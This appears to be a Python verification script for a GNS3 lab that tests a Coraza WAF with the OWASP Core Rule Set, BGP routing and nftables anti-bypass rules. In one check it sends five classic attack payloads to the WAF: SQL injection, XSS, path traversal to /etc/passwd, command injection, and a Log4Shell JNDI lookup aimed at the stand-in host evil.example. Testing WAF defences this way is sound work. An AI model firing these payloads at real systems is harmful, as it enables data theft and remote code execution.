#!/usr/bin/env python3
"""
End-to-End Automated Verification Suite for Demo #9:
OWASP Coraza Layer 7 WAF & Core Rule Set (CRS v4) Routed DMZ Protection Lab.

Proves 6 live security checks:
  Check 1: FRR eBGP (AS 65090 <-> AS 65091) Established + Coraza WAF + OWASP CRS v4 + nftables running
  Check 2: Anti-Bypass Layer 3/4 Firewall — Direct WAN-Client -> App-Backend (172.16.90.10:8080) DROPPED
  Check 3: Clean Legitimate Requests (/api/health & /api/search?q=network+security) pass with HTTP 200 OK
  Check 4: 5 Real OWASP Top 10 Attacks Blocked at Layer 7 (HTTP 403 Forbidden by Coraza CRS v4):
           SQLi (942xxx), XSS (941xxx), Path Traversal/LFI (930xxx), RCE/CMDi (932xxx), Log4Shell JNDI (944/932xxx)
  Check 5: Dual-Side Backend Isolation & JSON Audit Log Proof — App-Backend total_hits matches ONLY the 2
           legitimate requests (ZERO attack payloads reached backend!) & Coraza JSON audit captures exact CRS Rule IDs
  Check 6: Live transit wire PCAP archived (captures/coraza-waf-blocks.pcap) + kernel bypass drop counter > 0!

Usage:
  GNS3_SERVER=http://127.0.0.1:3080 python3 scripts/verify.py
"""
import json
import os
import shlex
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

GNS3_SERVER = os.environ.get("GNS3_SERVER", "http://127.0.0.1:3080").rstrip("/")
PROJECT_NAME = os.environ.get("GNS3_PROJECT_NAME", "ag-demo-coraza-owasp-waf-dmz")
ROOT = Path(__file__).resolve().parent.parent
CAPTURES = ROOT / "captures"
CAPTURES.mkdir(parents=True, exist_ok=True)


def api(method: str, path: str):
    url = f"{GNS3_SERVER}/v2{path}"
    req = urllib.request.Request(url, method=method)
    with urllib.request.urlopen(req, timeout=30) as resp:
        return json.loads(resp.read().decode())


def get_nodes():
    projs = api("GET", "/projects")
    pid = next(p["project_id"] for p in projs if p["name"] == PROJECT_NAME)
    nodes = api("GET", f"/projects/{pid}/nodes")
    return pid, {n["name"]: n for n in nodes}


def dexec(node, cmd: str):
    cid = node["properties"]["container_id"]
    p = subprocess.run(["docker", "exec", cid, "sh", "-c", cmd], capture_output=True)
    return p.returncode, p.stdout.decode(errors="ignore"), p.stderr.decode(errors="ignore")


def http_req(node, url: str, headers=None, timeout: float = 4.0):
    hdrs = headers or {}
    py = (
        "import sys, urllib.request, urllib.error\n"
        f"req = urllib.request.Request({url!r}, headers={hdrs!r})\n"
        "try:\n"
        f"  r = urllib.request.urlopen(req, timeout={timeout})\n"
        "  print(f'HTTP={r.status} ' + r.read().decode(errors='ignore').strip())\n"
        "except urllib.error.HTTPError as e:\n"
        "  print(f'HTTP={e.code}')\n"
        "except Exception as e:\n"
        "  print(f'ERR={e}')\n"
        "  sys.exit(1)\n"
    )
    return dexec(node, f"python3 -c {shlex.quote(py)}")


def main():
    pid, nodes = get_nodes()
    wan = nodes["WAN-Client"]
    waf = nodes["WAF-GW"]
    app = nodes["App-Backend"]

    # Restart App-Backend cleanly so hit counter starts at 0 for deterministic dual-side proof
    dexec(app, "[ -f /run/app_backend.pid ] && kill $(cat /run/app_backend.pid) 2>/dev/null || true; sleep 0.5; nohup python3 /opt/app_backend.py >/var/log/app_backend.log 2>&1 & echo $! > /run/app_backend.pid")
    dexec(waf, ": > /var/log/coraza-audit.log")
    time.sleep(1)

    lines, results = [], []

    def log(msg: str):
        print(msg)
        lines.append(msg)

    def record(name: str, ok: bool, detail: str):
        log(f"[{'PASS' if ok else 'FAIL'}] {name}: {detail}")
        results.append((name, ok))

    log("=== OWASP Coraza Layer 7 WAF & Core Rule Set (CRS v4) Verification ===")

    # Check 1: eBGP Established + Coraza WAF listening + nftables active
    _, bgp_out, _ = dexec(waf, "vtysh -c 'show ip bgp summary'")
    _, mod_out, _ = dexec(waf, "/usr/local/bin/caddy list-modules | grep http.handlers.waf")
    _, ss_out, _ = dexec(waf, "ss -tlnp | grep ':80 '")
    bgp_ok = ("10.255.90.1" in bgp_out and "65090" in bgp_out and "Idle" not in bgp_out and "Active" not in bgp_out)
    waf_ok = ("http.handlers.waf" in mod_out and ":80" in ss_out)
    log("\n--- Check 1: FRR eBGP (AS 65090 <-> AS 65091) & Coraza WAF Health ---")
    log(bgp_out.strip())
    log(f"Coraza module: {mod_out.strip()} | Listener: {ss_out.strip()}")
    record("Check 1 (FRR eBGP Established + Caddy Coraza WAF Active)", bgp_ok and waf_ok, f"ebgp_ok={bgp_ok}, waf_ok={waf_ok}")

    # Start live packet capture on WAF-GW eth0
    dexec(waf, "rm -f /tmp/coraza-waf-blocks.pcap; nohup tcpdump -i eth0 -w /tmp/coraza-waf-blocks.pcap -c 260 >/dev/null 2>&1 &")
    time.sleep(1)

    # Check 2: Direct WAN -> App-Backend WAF bypass attempt DROPPED by nftables
    log("\n--- Check 2: Direct WAF-Bypass Attempt (WAN-Client -> App-Backend 172.16.90.10:8080) ---")
    rc_byp, out_byp, _ = http_req(wan, "http://172.16.90.10:8080/api/health", timeout=2.5)
    bypass_blocked = (rc_byp != 0 and "HTTP=200" not in out_byp)
    log(f"Direct WAN -> App-Backend:8080 result: rc={rc_byp} out={out_byp.strip()}")
    record("Check 2 (Direct WAN -> App-Backend WAF Bypass Blocked)", bypass_blocked, f"bypass_blocked={bypass_blocked}")

    # Check 3: Clean legitimate requests through Coraza WAF
    log("\n--- Check 3: Clean Legitimate Web Requests Through Coraza WAF (172.16.90.1:80) ---")
    _, clean1, _ = http_req(wan, "http://172.16.90.1/api/health")
    _, clean2, _ = http_req(wan, "http://172.16.90.1/api/search?q=network+security")
    clean_ok = ("HTTP=200" in clean1 and "App-Backend" in clean1 and "HTTP=200" in clean2 and "App-Backend" in clean2)
    log(f"GET /api/health:                  {clean1.strip()}")
    log(f"GET /api/search?q=network+security: {clean2.strip()}")
    record("Check 3 (Legitimate Traffic Allowed HTTP 200 OK)", clean_ok, "both clean API requests proxied cleanly to App-Backend")

    # Check 4: 5 Real OWASP Top 10 Attack Vectors Blocked (HTTP 403 Forbidden)
    log("\n--- Check 4: Live OWASP Top 10 Attack Suite Against Coraza WAF (CRS v4) ---")
    attacks = [
        ("SQLi (CRS 942xxx)", "http://172.16.90.1/api/user?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", {}),
        ("XSS (CRS 941xxx)", "http://172.16.90.1/api/search?q=%3Cscript%3Ealert(1)%3C/script%3E", {}),
        ("Path Traversal / LFI (CRS 930xxx)", "http://172.16.90.1/api/file?name=../../../../etc/passwd", {}),
        ("OS Command Injection (CRS 932xxx)", "http://172.16.90.1/api/search?q=;cat%20/etc/passwd", {}),
        ("Log4Shell JNDI (CRS 944/932xxx)", "http://172.16.90.1/api/health", {"User-Agent": "${jndi:ldap://evil.example/exploit}"}),
    ]
    blocked_cnt = 0
    for label, url, hdrs in attacks:
        _, resp, _ = http_req(wan, url, headers=hdrs)
        is_403 = "HTTP=403" in resp
        if is_403:
            blocked_cnt += 1
        log(f"  {label:36s} -> {resp.strip():10s} ({'BLOCKED' if is_403 else 'MISSED!'})")
    record("Check 4 (5/5 OWASP Top 10 Attacks Blocked HTTP 403)", blocked_cnt == len(attacks), f"blocked={blocked_cnt}/{len(attacks)}")

    # Stop tcpdump & pull PCAP
    dexec(waf, "killall tcpdump 2>/dev/null || true")
    time.sleep(1)
    cid = waf["properties"]["container_id"]
    subprocess.run(["docker", "cp", f"{cid}:/tmp/coraza-waf-blocks.pcap", str(CAPTURES / "coraza-waf-blocks.pcap")], check=False)

    # Check 5: Dual-side App-Backend isolation proof + Coraza JSON audit log verification
    log("\n--- Check 5: Dual-Side Backend Isolation & Coraza JSON Audit Proof ---")
    _, stats_raw, _ = http_req(waf, "http://172.16.90.10:8080/api/stats")
    stats_json = json.loads(stats_raw.split("HTTP=200 ", 1)[1]) if "HTTP=200 " in stats_raw else {}
    _, audit_raw, _ = dexec(waf, "cat /var/log/coraza-audit.log")
    (CAPTURES / "coraza-audit.jsonl").write_text(audit_raw)
    audit_entries = [json.loads(ln) for ln in audit_raw.splitlines() if ln.strip()]
    import re
    rule_ids = sorted({
        str((m.get("data") or {}).get("id") or re.search(r'\[id "(\d+)"\]', m.get("error_message", "")).group(1))
        for e in audit_entries
        for m in e.get("messages", [])
        if (m.get("data") or {}).get("id") or re.search(r'\[id "(\d+)"\]', m.get("error_message", ""))
    })
    backend_isolated = (stats_json.get("total_hits") == 2)
    audit_ok = (len(audit_entries) >= 5 and len(rule_ids) >= 5)
    log(f"App-Backend /api/stats: {json.dumps(stats_json)}")
    log(f"Coraza JSON Audit Transactions: {len(audit_entries)} | Triggered OWASP CRS Rule IDs: {', '.join(rule_ids[:15])}")
    record(
        "Check 5 (Zero Attacks Reached Backend + Coraza CRS Audit Logged)",
        backend_isolated and audit_ok,
        f"backend_total_hits={stats_json.get('total_hits')} (expected 2), audit_events={len(audit_entries)}, unique_crs_rules={len(rule_ids)}",
    )

    # Check 6: Live nftables bypass drop counter + PCAP captured
    log("\n--- Check 6: Kernel nftables Anti-Bypass Counter & Wire PCAP ---")
    _, nft_out, _ = dexec(waf, "nft list table inet waf_perimeter")
    pcap_size = (CAPTURES / "coraza-waf-blocks.pcap").stat().st_size if (CAPTURES / "coraza-waf-blocks.pcap").exists() else 0
    nft_dropped = ("counter packets 0" not in nft_out and "drop" in nft_out)
    log(nft_out.strip())
    log(f"PCAP captured: captures/coraza-waf-blocks.pcap ({pcap_size:,} bytes)")
    record(
        "Check 6 (nftables Anti-Bypass Drop Counter > 0 + Wire PCAP)",
        nft_dropped and pcap_size > 1000,
        f"nft_bypass_counter_nonzero={nft_dropped}, pcap_bytes={pcap_size}",
    )

    passed = sum(1 for _, ok in results if ok)
    log(f"\nSUMMARY: {passed}/{len(results)} CHECKS PASSED")
    (CAPTURES / "verify-output.txt").write_text("\n".join(lines) + "\n")
    sys.exit(0 if passed == len(results) else 1)


if __name__ == "__main__":
    main()
